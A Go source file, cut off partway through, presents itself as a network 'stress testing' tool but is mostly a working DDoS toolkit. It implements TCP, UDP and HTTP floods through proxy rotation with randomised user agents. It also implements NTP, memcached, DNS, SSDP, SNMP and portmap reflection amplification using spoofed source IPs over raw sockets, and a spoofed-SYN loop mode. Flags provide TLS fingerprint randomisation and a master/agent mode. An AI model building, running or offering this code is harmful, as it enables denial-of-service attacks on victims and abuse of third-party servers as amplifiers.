// 现代网络压力测试工具（2026+）
package main

import (
	"bufio"
	"bytes"
	"context"
	crand "crypto/rand"
	"crypto/tls"
	"encoding/binary"
	"encoding/json"
	"flag"
	"fmt"
	"html/template"
	"io"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"os/signal"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"text/tabwriter"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/proxy"
	"golang.org/x/time/rate"

	"github.com/quic-go/quic-go"
)

// 命令行参数结构
type Flags struct {
	// 通用参数
	Target      string
	Port        int
	Mode        string
	Concurrency int
	Duration    int
	PacketSize  int
	RateLimit   int
	ProxyFile   string
	ShowHelp    bool

	// TCP/UDP 特定
	RandomPort bool
	Adaptive   bool

	// HTTP 特定
	HTTPMethod string
	HTTPPath   string
	TLS        bool
	HTTP2      bool

	// 反射放大特定
	ReflectType   string
	ReflectorFile string

	// TLS 洪水特定
	TLSSni       string
	TLSRandomize bool

	// 多进程特定
	Processes   int
	CPUAffinity bool

	// 高性能IO特定
	IOUring bool
	AFXDP   bool

	// Agent 模式
	AgentMode  bool
	MasterAddr string

	// QUIC
	QUIC bool

	// 总流量限制
	TotalTraffic int64

	// 向导模式
	Wizard bool

	// 报告相关
	ReportFile   string
	ReportFormat string
}

var flags Flags
var randMu sync.Mutex

func init() {
	flag.StringVar(&flags.Target, "t", "", "目标 IP 或域名")
	flag.IntVar(&flags.Port, "p", 80, "目标端口")
	flag.StringVar(&flags.Mode, "m", "tcp", "模式: tcp/udp/http/reflect/loop/tlsflood/quic")
	flag.IntVar(&flags.Concurrency, "c", 100, "并发协程数")
	flag.IntVar(&flags.Duration, "d", 10, "持续时间(秒)")
	flag.IntVar(&flags.PacketSize, "s", 1024, "包大小(字节)")
	flag.IntVar(&flags.RateLimit, "r", 0, "每秒发包限制(0=无限制)")
	flag.StringVar(&flags.ProxyFile, "f", "", "代理列表文件")
	flag.BoolVar(&flags.ShowHelp, "h", false, "显示帮助")

	flag.BoolVar(&flags.RandomPort, "k", false, "随机源端口")
	flag.BoolVar(&flags.Adaptive, "a", false, "自适应速率")

	flag.StringVar(&flags.HTTPMethod, "x", "GET", "HTTP 方法")
	flag.StringVar(&flags.HTTPPath, "path", "/", "HTTP 路径")
	flag.BoolVar(&flags.TLS, "e", false, "启用 TLS")
	flag.BoolVar(&flags.HTTP2, "2", false, "启用 HTTP/2")

	flag.StringVar(&flags.ReflectType, "b", "ntp", "反射类型")
	flag.StringVar(&flags.ReflectorFile, "l", "", "反射器列表文件")

	flag.StringVar(&flags.TLSSni, "q", "", "TLS SNI")
	flag.BoolVar(&flags.TLSRandomize, "z", true, "TLS指纹随机化")

	flag.IntVar(&flags.Processes, "n", 1, "进程数")
	flag.BoolVar(&flags.CPUAffinity, "o", false, "CPU绑定(Linux only)")

	flag.BoolVar(&flags.IOUring, "i", false, "io_uring(Linux only)")
	flag.BoolVar(&flags.AFXDP, "u", false, "AF_XDP(Linux only)")

	flag.BoolVar(&flags.AgentMode, "g", false, "Agent模式")
	flag.StringVar(&flags.MasterAddr, "j", "http://127.0.0.1:8080", "Master地址")

	flag.BoolVar(&flags.QUIC, "quic", false, "启用 QUIC")

	flag.Int64Var(&flags.TotalTraffic, "total", 1099511627776, "总流量限制(字节)，默认1T")

	flag.BoolVar(&flags.Wizard, "w", false, "启用向导配置模式")
	flag.StringVar(&flags.ReportFile, "report", "", "报告输出文件路径")
	flag.StringVar(&flags.ReportFormat, "report-format", "text", "报告格式: text/json/html")

	// 长参数别名
	flag.StringVar(&flags.Target, "target", "", "")
	flag.IntVar(&flags.Port, "port", 80, "")
	flag.StringVar(&flags.Mode, "mode", "tcp", "")
	flag.IntVar(&flags.Concurrency, "conn", 100, "")
	flag.IntVar(&flags.Duration, "time", 10, "")
	flag.IntVar(&flags.PacketSize, "size", 1024, "")
	flag.IntVar(&flags.RateLimit, "rate", 0, "")
	flag.StringVar(&flags.ProxyFile, "proxyfile", "", "")
	flag.BoolVar(&flags.RandomPort, "randomport", false, "")
	flag.BoolVar(&flags.Adaptive, "adaptive", false, "")
	flag.StringVar(&flags.HTTPMethod, "http-method", "GET", "")
	flag.StringVar(&flags.HTTPPath, "http-path", "/", "")
	flag.BoolVar(&flags.TLS, "tls", false, "")
	flag.BoolVar(&flags.HTTP2, "http2", false, "")
	flag.StringVar(&flags.ReflectType, "reflect-type", "ntp", "")
	flag.StringVar(&flags.ReflectorFile, "reflector-list", "", "")
	flag.StringVar(&flags.TLSSni, "tls-sni", "", "")
	flag.BoolVar(&flags.TLSRandomize, "tls-randomize", true, "")
	flag.IntVar(&flags.Processes, "processes", 1, "")
	flag.BoolVar(&flags.CPUAffinity, "cpu-affinity", false, "")
	flag.BoolVar(&flags.IOUring, "io-uring", false, "")
	flag.BoolVar(&flags.AFXDP, "af-xdp", false, "")
	flag.BoolVar(&flags.AgentMode, "agent", false, "")
	flag.StringVar(&flags.MasterAddr, "master", "http://127.0.0.1:8080", "")
	flag.BoolVar(&flags.QUIC, "quic-enable", false, "")
	flag.BoolVar(&flags.Wizard, "wizard", false, "")
	flag.StringVar(&flags.ReportFile, "report-file", "", "")
	flag.StringVar(&flags.ReportFormat, "report-fmt", "text", "")
}

var (
	sentPackets     int64
	sentBytes       int64
	failed          int64
	startTime       time.Time
	adaptiveSuccess int64
	adaptiveFailed  int64
)

func usage() {
	fmt.Println("stresser - 现代网络压力测试工具")
	fmt.Println("\n用法: stresser -t <目标> [选项]")
	fmt.Println("\n基础参数:")
	fmt.Println("  -t <目标>     目标 IP/域名 (必需)")
	fmt.Println("  -p <端口>     目标端口 (默认: 80)")
	fmt.Println("  -m <模式>     tcp/udp/http/reflect/loop/tlsflood/quic (默认: tcp)")
	fmt.Println("  -c <并发>     并发数 (默认: 100)")
	fmt.Println("  -d <秒>       持续时间 (默认: 10)")
	fmt.Println("  -h           显示帮助")
	fmt.Println("\n进阶参数:")
	fmt.Println("  -s <大小>     包大小(字节)")
	fmt.Println("  -r <速率>     每秒发包限制")
	fmt.Println("  -f <文件>     代理/反射器列表")
	fmt.Println("  -k           随机源端口")
	fmt.Println("  -a           自适应速率")
	fmt.Println("  -x <方法>     HTTP方法")
	fmt.Println("  -path <路径>  HTTP路径")
	fmt.Println("  -e           启用TLS")
	fmt.Println("  -2           启用HTTP/2")
	fmt.Println("  -b <类型>     反射类型(ntp/memcached/dns/ssdp/snmp/portmap)")
	fmt.Println("  -q <SNI>      TLS SNI")
	fmt.Println("  -z           禁用TLS指纹随机化")
	fmt.Println("  -n <进程数>   多进程")
	fmt.Println("  -o           CPU绑定(Linux only)")
	fmt.Println("  -i           io_uring(Linux only)")
	fmt.Println("  -u           AF_XDP(Linux only)")
	fmt.Println("  -g           Agent模式")
	fmt.Println("  -j <地址>     Master地址")
	fmt.Println("  --quic       启用 QUIC")
	fmt.Println("  --total      总流量限制(字节)")
	fmt.Println("  -w           启用向导配置模式")
	fmt.Println("  --report     报告输出文件路径")
	fmt.Println("  --report-format 报告格式: text/json/html (默认:text)")
	fmt.Println("\n示例:")
	fmt.Println("  stresser -t example.com -p 80 -m udp -c 100 -d 10")
	fmt.Println("  stresser -t example.com -p 443 -m tlsflood -q fake.com -c 50")
	fmt.Println("  stresser -t example.com -m http -e -2 -c 200")
}

func main() {
	flag.Usage = usage
	flag.Parse()
	if flags.ShowHelp {
		flag.Usage()
		return
	}
	runtime.GOMAXPROCS(runtime.NumCPU())

	var seed int64
	err := binary.Read(crand.Reader, binary.BigEndian, &seed)
	if err != nil {
		seed = time.Now().UnixNano()
	}
	rand.Seed(seed)

	if flags.Wizard || flags.Target == "" && !flags.AgentMode {
		runWizard()
		return
	}

	if flags.AgentMode {
		runAgent()
	} else {
		runSingle()
	}
}

func loadLines(filename string) ([]string, error) {
	if filename == "" {
		return nil, nil
	}
	file, err := os.Open(filename)
	if err != nil {
		return nil, err
	}
	defer file.Close()

	var lines []string
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" && !strings.HasPrefix(line, "#") {
			lines = append(lines, line)
		}
	}
	return lines, scanner.Err()
}

func checkRoot() bool {
	if runtime.GOOS != "linux" {
		return false
	}
	return os.Getuid() == 0
}

func max(a, b int64) int64 {
	if a > b {
		return a
	}
	return b
}

func min(a, b int64) int64 {
	if a < b {
		return a
	}
	return b
}

var payloadPool = sync.Pool{
	New: func() interface{} {
		return make([]byte, 65536)
	},
}

func getRandomPayload(size int) []byte {
	buf := payloadPool.Get().([]byte)
	if size > len(buf) {
		buf = make([]byte, size)
	} else {
		buf = buf[:size]
	}
	crand.Read(buf)
	return buf
}

func putPayload(buf []byte) {
	if len(buf) <= 65536 {
		payloadPool.Put(buf)
	}
}

func getRandomPort() int {
	randMu.Lock()
	defer randMu.Unlock()
	return 1024 + rand.Intn(65535-1024)
}

func getRandomInt(n int) int {
	randMu.Lock()
	defer randMu.Unlock()
	return rand.Intn(n)
}

func statsPrinter(ctx context.Context) {
	ticker := time.NewTicker(2 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			p := atomic.LoadInt64(&sentPackets)
			b := atomic.LoadInt64(&sentBytes)
			f := atomic.LoadInt64(&failed)
			elapsed := time.Since(startTime).Seconds()
			if elapsed > 0 {
				fmt.Printf("[进度] 包:%d | 字节:%d MB | 失败:%d | 速率:%.1f pps\n",
					p, b/1024/1024, f, float64(p)/elapsed)
			}
		}
	}
}

type WorkerStats struct {
	Sent   int64
	Failed int64
}

type BaseWorker struct {
	ctx       context.Context
	limiter   *rate.Limiter
	payload   []byte
	batchSize int
}

func NewBaseWorker(ctx context.Context, rateLimit, batchSize int) *BaseWorker {
	var limiter *rate.Limiter
	if rateLimit > 0 {
		limiter = rate.NewLimiter(rate.Limit(rateLimit), rateLimit*2)
	}
	return &BaseWorker{
		ctx:       ctx,
		limiter:   limiter,
		batchSize: batchSize,
	}
}

func (w *BaseWorker) WaitBatch() bool {
	if w.limiter == nil {
		return true
	}
	err := w.limiter.WaitN(w.ctx, w.batchSize)
	return err == nil
}

func (w *BaseWorker) WaitOne() bool {
	if w.limiter == nil {
		return true
	}
	err := w.limiter.Wait(w.ctx)
	return err == nil
}

type tcpConnPool struct {
	mu      sync.Mutex
	conns   []net.Conn
	addr    string
	proxies []string
}

func newTCPConnPool(addr string, proxies []string, size int) *tcpConnPool {
	p := &tcpConnPool{addr: addr, proxies: proxies}
	for i := 0; i < size; i++ {
		conn, err := dialTCP(addr, proxies)
		if err == nil {
			p.conns = append(p.conns, conn)
		}
	}
	return p
}

func (p *tcpConnPool) Get() net.Conn {
	p.mu.Lock()
	defer p.mu.Unlock()
	if len(p.conns) == 0 {
		conn, err := dialTCP(p.addr, p.proxies)
		if err != nil {
			return nil
		}
		return conn
	}
	conn := p.conns[len(p.conns)-1]
	p.conns = p.conns[:len(p.conns)-1]
	return conn
}

func (p *tcpConnPool) Put(conn net.Conn) {
	if conn == nil {
		return
	}
	p.mu.Lock()
	defer p.mu.Unlock()
	p.conns = append(p.conns, conn)
}

func dialTCP(addr string, proxies []string) (net.Conn, error) {
	if len(proxies) > 0 {
		proxyURLStr := proxies[getRandomInt(len(proxies))]
		proxyURL, err := url.Parse(proxyURLStr)
		if err != nil {
			return nil, err
		}
		dialer, err := proxy.FromURL(proxyURL, proxy.Direct)
		if err != nil {
			return nil, err
		}
		return dialer.Dial("tcp", addr)
	}
	return net.DialTimeout("tcp", addr, 3*time.Second)
}

func tcpWorker(ctx context.Context, pool *tcpConnPool, payload []byte, limiter *rate.Limiter) {
	batchSize := 10

	for {
		select {
		case <-ctx.Done():
			return
		default:
			if limiter != nil {
				if err := limiter.WaitN(ctx, batchSize); err != nil {
					continue
				}
			}

			for b := 0; b < batchSize; b++ {
				conn := pool.Get()
				if conn == nil {
					atomic.AddInt64(&failed, 1)
					continue
				}

				_, err := conn.Write(payload)
				if err != nil {
					atomic.AddInt64(&failed, 1)
					conn.Close()
				} else {
					atomic.AddInt64(&sentPackets, 1)
					atomic.AddInt64(&sentBytes, int64(len(payload)))
					pool.Put(conn)
				}
			}
			time.Sleep(time.Millisecond)
		}
	}
}

func runTCP(ctx context.Context) {
	addr := fmt.Sprintf("%s:%d", flags.Target, flags.Port)
	proxies, _ := loadLines(flags.ProxyFile)
	pool := newTCPConnPool(addr, proxies, flags.Concurrency)

	payload := getRandomPayload(flags.PacketSize)
	defer putPayload(payload)

	var limiter *rate.Limiter
	if flags.RateLimit > 0 {
		limiter = rate.NewLimiter(rate.Limit(flags.RateLimit), flags.RateLimit*2)
	}

	var wg sync.WaitGroup
	for i := 0; i < flags.Concurrency; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			tcpWorker(ctx, pool, payload, limiter)
		}()
	}
	wg.Wait()
}

type udpConnPool struct {
	mu      sync.Mutex
	conns   []*net.UDPConn
	dstAddr *net.UDPAddr
}

func newUDPConnPool(dstAddr *net.UDPAddr, size int) *udpConnPool {
	p := &udpConnPool{dstAddr: dstAddr}
	for i := 0; i < size; i++ {
		conn, err := net.DialUDP("udp", nil, dstAddr)
		if err == nil {
			p.conns = append(p.conns, conn)
		}
	}
	return p
}

func (p *udpConnPool) Get() *net.UDPConn {
	p.mu.Lock()
	defer p.mu.Unlock()
	if len(p.conns) == 0 {
		conn, err := net.DialUDP("udp", nil, p.dstAddr)
		if err != nil {
			return nil
		}
		return conn
	}
	conn := p.conns[len(p.conns)-1]
	p.conns = p.conns[:len(p.conns)-1]
	return conn
}

func (p *udpConnPool) Put(conn *net.UDPConn) {
	if conn == nil {
		return
	}
	p.mu.Lock()
	defer p.mu.Unlock()
	p.conns = append(p.conns, conn)
}

func udpWorker(ctx context.Context, pool *udpConnPool, payload []byte, limiter *rate.Limiter) {
	batchSize := 10

	for {
		select {
		case <-ctx.Done():
			return
		default:
			if limiter != nil {
				if err := limiter.WaitN(ctx, batchSize); err != nil {
					continue
				}
			}

			for b := 0; b < batchSize; b++ {
				conn := pool.Get()
				if conn == nil {
					atomic.AddInt64(&failed, 1)
					continue
				}

				_, err := conn.Write(payload)
				if err != nil {
					atomic.AddInt64(&failed, 1)
					conn.Close()
				} else {
					atomic.AddInt64(&sentPackets, 1)
					atomic.AddInt64(&sentBytes, int64(len(payload)))
					pool.Put(conn)
				}
			}
			time.Sleep(time.Millisecond)
		}
	}
}

func runUDP(ctx context.Context) {
	if flags.IOUring && runtime.GOOS == "linux" {
		fmt.Println("[警告] io_uring 需要额外的系统配置和库支持，已降级到普通UDP模式")
	}

	dstAddr, err := net.ResolveUDPAddr("udp", fmt.Sprintf("%s:%d", flags.Target, flags.Port))
	if err != nil {
		fmt.Printf("解析目标失败: %v\n", err)
		return
	}
	pool := newUDPConnPool(dstAddr, flags.Concurrency*2)

	payload := getRandomPayload(flags.PacketSize)
	defer putPayload(payload)

	var limiter *rate.Limiter
	if flags.RateLimit > 0 {
		limiter = rate.NewLimiter(rate.Limit(flags.RateLimit), flags.RateLimit*2)
	}

	var wg sync.WaitGroup
	for i := 0; i < flags.Concurrency; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			udpWorker(ctx, pool, payload, limiter)
		}()
	}
	wg.Wait()
}

func httpWorker(ctx context.Context, proxies []string, limiter *rate.Limiter) {
	transport := &http.Transport{
		MaxIdleConnsPerHost: 100,
		IdleConnTimeout:     90 * time.Second,
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true,
			ServerName:         flags.Target,
		},
	}

	if len(proxies) > 0 {
		proxyURL, err := url.Parse(proxies[getRandomInt(len(proxies))])
		if err == nil {
			transport.Proxy = http.ProxyURL(proxyURL)
		}
	}

	if flags.HTTP2 {
		http2.ConfigureTransport(transport)
	}

	client := &http.Client{
		Transport: transport,
		Timeout:   5 * time.Second,
	}

	urlStr := fmt.Sprintf("%s://%s:%d%s", map[bool]string{true: "https", false: "http"}[flags.TLS], flags.Target, flags.Port, flags.HTTPPath)

	uas := []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
		"Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
	}

	for {
		select {
		case <-ctx.Done():
			return
		default:
			if limiter != nil {
				if err := limiter.Wait(ctx); err != nil {
					continue
				}
			}

			var body io.Reader
			var payload []byte
			if flags.PacketSize > 0 && (flags.HTTPMethod == "POST" || flags.HTTPMethod == "PUT") {
				payload = getRandomPayload(flags.PacketSize)
				body = bytes.NewReader(payload)
			}

			req, err := http.NewRequest(flags.HTTPMethod, urlStr, body)
			if err != nil {
				atomic.AddInt64(&failed, 1)
				atomic.AddInt64(&adaptiveFailed, 1)
				if payload != nil {
					putPayload(payload)
				}
				time.Sleep(10 * time.Millisecond)
				continue
			}
			req.Header.Set("User-Agent", uas[getRandomInt(len(uas))])
			req.Header.Set("Accept", "*/*")
			req.Header.Set("Connection", "keep-alive")

			resp, err := client.Do(req)
			if err != nil {
				atomic.AddInt64(&failed, 1)
				atomic.AddInt64(&adaptiveFailed, 1)
			} else {
				atomic.AddInt64(&sentPackets, 1)
				atomic.AddInt64(&sentBytes, int64(flags.PacketSize))
				atomic.AddInt64(&adaptiveSuccess, 1)
				resp.Body.Close()
			}

			if payload != nil {
				putPayload(payload)
			}

			time.Sleep(10 * time.Millisecond)
		}
	}
}

func runHTTP(ctx context.Context) {
	proxies, _ := loadLines(flags.ProxyFile)

	var limiter *rate.Limiter
	if flags.RateLimit > 0 {
		limiter = rate.NewLimiter(rate.Limit(flags.RateLimit), 100)
	}

	var adaptiveRate int64 = 100
	if flags.Adaptive {
		limiter = rate.NewLimiter(rate.Limit(adaptiveRate), 100)

		go func() {
			ticker := time.NewTicker(time.Second)
			defer ticker.Stop()

			for {
				select {
				case <-ctx.Done():
					return
				case <-ticker.C:
					success := atomic.SwapInt64(&adaptiveSuccess, 0)
					fail := atomic.SwapInt64(&adaptiveFailed, 0)
					total := success + fail

					if total > 0 {
						failureRate := float64(fail) / float64(total)
						if failureRate > 0.3 {
							newRate := max(int64(10), adaptiveRate*90/100)
							limiter.SetLimit(rate.Limit(newRate))
							adaptiveRate = newRate
						} else if failureRate < 0.1 && adaptiveRate < 10000 {
							newRate := min(int64(10000), adaptiveRate*110/100)
							limiter.SetLimit(rate.Limit(newRate))
							adaptiveRate = newRate
						}
					}
				}
			}
		}()
	}

	var wg sync.WaitGroup
	for i := 0; i < flags.Concurrency; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			httpWorker(ctx, proxies, limiter)
		}()
	}
	wg.Wait()
}

func checksum(data []byte) uint16 {
	var sum uint32
	for i := 0; i < len(data); i += 2 {
		sum += uint32(data[i])<<8 | uint32(data[i+1])
	}
	if len(data)%2 == 1 {
		sum += uint32(data[len(data)-1]) << 8
	}
	for sum>>16 != 0 {
		sum = (sum & 0xFFFF) + (sum >> 16)
	}
	return ^uint16(sum)
}

func buildUDPPacket(srcIP, dstIP net.IP, srcPort, dstPort int, payload []byte) []byte {
	udpHeader := make([]byte, 8)
	binary.BigEndian.PutUint16(udpHeader[0:2], uint16(srcPort))
	binary.BigEndian.PutUint16(udpHeader[2:4], uint16(dstPort))
	length := 8 + len(payload)
	binary.BigEndian.PutUint16(udpHeader[4:6], uint16(length))
	binary.BigEndian.PutUint16(udpHeader[6:8], 0)

	udpPacket := append(udpHeader, payload...)

	pseudo := make([]byte, 12)
	copy(pseudo[0:4], srcIP.To4())
	copy(pseudo[4:8], dstIP.To4())
	pseudo[8] = 0
	pseudo[9] = 17
	binary.BigEndian.PutUint16(pseudo[10:12], uint16(length))

	total := append(pseudo, udpPacket...)
	sum := checksum(total)
	binary.BigEndian.PutUint16(udpPacket[6:8], sum)

	return udpPacket
}

func buildIPPacket(srcIP, dstIP net.IP, protocol uint8, payload []byte) []byte {
	totalLen := 20 + len(payload)
	ipHeader := make([]byte, 20)
	ipHeader[0] = 0x45
	binary.BigEndian.PutUint16(ipHeader[2:4], uint16(totalLen))
	ipHeader[8] = 64
	ipHeader[9] = protocol
	copy(ipHeader[12:16], srcIP.To4())
	copy(ipHeader[16:20], dstIP.To4())
	binary.BigEndian.PutUint16(ipHeader[10:12], checksum(ipHeader))

	return append(ipHeader, payload...)
}

func buildTCPHeader(srcPort, dstPort uint16, seq, ack uint32, flags uint8) []byte {
	tcpHeader := make([]byte, 20)
	binary.BigEndian.PutUint16(tcpHeader[0:2], srcPort)
	binary.BigEndian.PutUint16(tcpHeader[2:4], dstPort)
	binary.BigEndian.PutUint32(tcpHeader[4:8], seq)
	binary.BigEndian.PutUint32(tcpHeader[8:12], ack)
	tcpHeader[12] = 0x50
	tcpHeader[13] = flags
	binary.BigEndian.PutUint16(tcpHeader[14:16], 8192)
	binary.BigEndian.PutUint16(tcpHeader[16:18], 0)
	binary.BigEndian.PutUint16(tcpHeader[18:20], 0)
	return tcpHeader
}

func buildTCPPacket(srcIP, dstIP net.IP, srcPort, dstPort uint16, seq, ack uint32, flags uint8) []byte {
	tcpHeader := buildTCPHeader(srcPort, dstPort, seq, ack, flags)

	pseudo := make([]byte, 12)
	copy(pseudo[0:4], srcIP.To4())
	copy(pseudo[4:8], dstIP.To4())
	pseudo[8] = 0
	pseudo[9] = 6
	binary.BigEndian.PutUint16(pseudo[10:12], uint16(len(tcpHeader)))

	total := append(pseudo, tcpHeader...)
	sum := checksum(total)
	binary.BigEndian.PutUint16(tcpHeader[16:18], sum)

	return buildIPPacket(srcIP, dstIP, 6, tcpHeader)
}

func getReflectRequest(reflectType string) ([]byte, int) {
	switch reflectType {
	case "ntp":
		return []byte{0x17, 0x00, 0x03, 0x2a, 0x00, 0x00, 0x00, 0x00}, 123
	case "memcached":
		return []byte{0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x73, 0x74, 0x61, 0x74, 0x73, 0x0d, 0x0a}, 11211
	case "dns":
		return []byte{0x00, 0x00, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x07, 0x65, 0x78, 0x61, 0x6d, 0x70, 0x6c, 0x65, 0x03, 0x63, 0x6f, 0x6d, 0x00, 0x00, 0xff, 0x00, 0x01}, 53
	case "ssdp":
		return []byte("M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: \"ssdp:discover\"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n"), 1900
	case "snmp":
		return []byte{0x30, 0x26, 0x02, 0x01, 0x01, 0x04, 0x06, 0x70, 0x75, 0x62, 0x6c, 0x69, 0x63, 0xa5, 0x19, 0x02, 0x04, 0x64, 0x23, 0x4d, 0x5b, 0x02, 0x01, 0x00, 0x02, 0x01, 0x7f, 0x30, 0x0b, 0x30, 0x09, 0x06, 0x05, 0x2b, 0x06, 0x01, 0x02, 0x01, 0x05, 0x00}, 161
	case "portmap":
		return []byte{0x70, 0x6d, 0x61, 0x70, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0x00, 0x01, 0x86, 0xa0, 0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00, 0x03, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00}, 111
	default:
		return []byte{0x17, 0x00, 0x03, 0x2a, 0x00, 0x00, 0x00, 0x00}, 123
	}
}

func reflectWorkerRaw(ctx context.Context, targetIP net.IP, reflectors []string, requestPacket []byte, defaultPort int, limiter *rate.Limiter) {
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_RAW, syscall.IPPROTO_UDP)
	if err != nil {
		fmt.Printf("[警告] 无法创建原始套接字，需要 root 权限: %v\n", err)
		return
	}
	defer syscall.Close(syscall.Handle(fd))

	for {
		select {
		case <-ctx.Done():
			return
		default:
			if limiter != nil {
				if err := limiter.Wait(ctx); err != nil {
					continue
				}
			}

			reflector := reflectors[getRandomInt(len(reflectors))]
			reflectorAddr, err := net.ResolveUDPAddr("udp", reflector)
			if err != nil {
				atomic.AddInt64(&failed, 1)
				continue
			}
			if reflectorAddr.Port == 0 {
				reflectorAddr.Port = defaultPort
			}

			srcPort := getRandomPort()
			if flags.RandomPort {
				srcPort = rand.Intn(65535)
			}

			udpPacket := buildUDPPacket(targetIP, reflectorAddr.IP, srcPort, reflectorAddr.Port, requestPacket)
			ipPacket := buildIPPacket(targetIP, reflectorAddr.IP, 17, udpPacket)

			addr := syscall.SockaddrInet4{}
			copy(addr.Addr[:], reflectorAddr.IP.To4())
			addr.Port = reflectorAddr.Port

			err = syscall.Sendto(syscall.Handle(fd), ipPacket, 0, &addr)
			if err != nil {
				atomic.AddInt64(&failed, 1)
			} else {
				atomic.AddInt64(&sentPackets, 1)
				atomic.AddInt64(&sentBytes, int64(len(ipPacket)))
			}
			time.Sleep(time.Duration(1+getRandomInt(5)) * time.Millisecond)
		}
	}
}

func reflectWorkerFallback(ctx context.Context, targetIP net.IP, reflectors []string, requestPacket []byte, defaultPort int, limiter *rate.Limiter) {
	fmt.Println("[警告] 使用降级模式，无法伪造源IP，反射攻击效果有限")

	for {
		select {
		case <-ctx.Done():
			return
		default:
			if limiter != nil {
				if err := limiter.Wait(ctx); err != nil {
					continue
				}
			}

			reflector := reflectors[getRandomInt(len(reflectors))]
			reflectorAddr, err := net.ResolveUDPAddr("udp", reflector)
			if err != nil {
				atomic.AddInt64(&failed, 1)
				continue
			}
			if reflectorAddr.Port == 0 {
				reflectorAddr.Port = defaultPort
			}

			conn, err := net.DialUDP("udp", nil, reflectorAddr)
			if err != nil {
				atomic.AddInt64(&failed, 1)
				continue
			}
			_, err = conn.Write(requestPacket)
			conn.Close()
			if err != nil {
				atomic.AddInt64(&failed, 1)
			} else {
				atomic.AddInt64(&sentPackets, 1)
				atomic.AddInt64(&sentBytes, int64(len(requestPacket)))
			}
			time.Sleep(1 * time.Millisecond)
		}
	}
}

func runReflect(ctx context.Context) {
	if flags.ReflectorFile == "" {
		fmt.Println("反射模式需要指定 -reflector-list")
		return
	}
	reflectors, err := loadLines(flags.ReflectorFile)
	if err != nil {
		fmt.Printf("加载反射器失败: %v\n", err)
		return
	}
	if len(reflectors) == 0 {
		fmt.Println("反射器列表为空")
		return
	}
	fmt.Printf("已加载 %d 个反射器\n", len(reflectors))

	targetIP := net.ParseIP(flags.Target)
	if targetIP == nil {
		ips, err := net.LookupIP(flags.Target)
		if err != nil || len(ips) == 0 {
			fmt.Println("解析目标IP失败")
			return
		}
		targetIP = ips[0]
	}

	requestPacket, defaultPort := getReflectRequest(flags.ReflectType)

	var limiter *rate.Limiter
	if flags.RateLimit > 0 {
		limiter = rate.NewLimiter(rate.Limit(flags.RateLimit), 10)
	}

	if checkRoot() && runtime.GOOS == "linux" {
		var wg sync.WaitGroup
		for i := 0; i < flags.Concurrency; i++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				reflectWorkerRaw(ctx, targetIP, reflectors, requestPacket, defaultPort, limiter)
			}()
		}
		wg.Wait()
	} else {
		if !checkRoot() {
			fmt.Println("[警告] 需要 root 权限才能伪造源IP，请使用 sudo 运行")
		}
		if runtime.GOOS != "linux" {
			fmt.Println("[警告] 反射放大攻击仅在 Linux 上支持")
		}
		reflectWorkerFallback(ctx, targetIP, reflectors, requestPacket, defaultPort, limiter)
	}
}

func loopWorker(ctx context.Context, targetIP net.IP, reflectors []string, limiter *rate.Limiter) {
	if !checkRoot() || runtime.GOOS != "linux" {
		fmt.Println("[警告] Loop模式需要root权限和Linux系统")
		return
	}

	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_RAW, syscall.IPPROTO_TCP)
	if err != nil {
		fmt.Printf("[警告] 无法创建原始套接字: %v\n", err)
		return
	}
	defer syscall.Close(syscall.Handle(fd))

	for {
		select {
		case <-ctx.Done():
			return
		default:
			if limiter != nil {
				if err := limiter.Wait(ctx); err != nil {
					continue
				}
			}

			reflector := reflectors[getRandomInt(len(reflectors))]
			reflectorAddr, err := net.ResolveTCPAddr("tcp", reflector)
			if err != nil {
				atomic.AddInt64(&failed, 1)
				continue
			}
			if reflectorAddr.Port == 0 {
				reflectorAddr.Port = 80
			}

			srcPort := uint16(getRandomPort())
			seq := uint32(rand.Int63())

			ipPacket := buildTCPPacket(targetIP, reflectorAddr.IP, srcPort, uint16(reflectorAddr.Port), seq, 0, 0x02)

			addr := syscall.SockaddrInet4{}
			copy(addr.Addr[:], reflectorAddr.IP.To4())
			addr.Port = reflectorAddr.Port

			err = syscall.Sendto(syscall.Handle(fd), ipPacket, 0, &addr)
			if err != nil {
				atomic.AddInt64(&failed, 1)
			} else {
				atomic.AddInt64(&sentPackets, 1)
				atomic.AddInt64(&sentBytes, int64(len(ipPacket)))
			}
			time.Sleep(1 * time.Millisecond)
		}
	}
}

func runLoop(ctx context.Context) {
	if flags.ReflectorFile == "" {
		fmt.Println("Loop模式需要指定 -reflector-list")
		return
	}
	reflectors, err := loadLines(flags.ReflectorFile)
	if err != nil {
		fmt.Printf("加载反射器失败: %v\n", err)
		return
	}

	targetIP := net.ParseIP(flags.Target)
	if targetIP == nil {
		ips, err := net.LookupIP(flags.Target)
		if err != nil || len(ips) == 0 {
			fmt.Println("解析目标IP失败")
			return
		}
		targetIP = ips[0]
	}

	var limiter *rate.Limiter
	if flags.RateLimit > 0 {
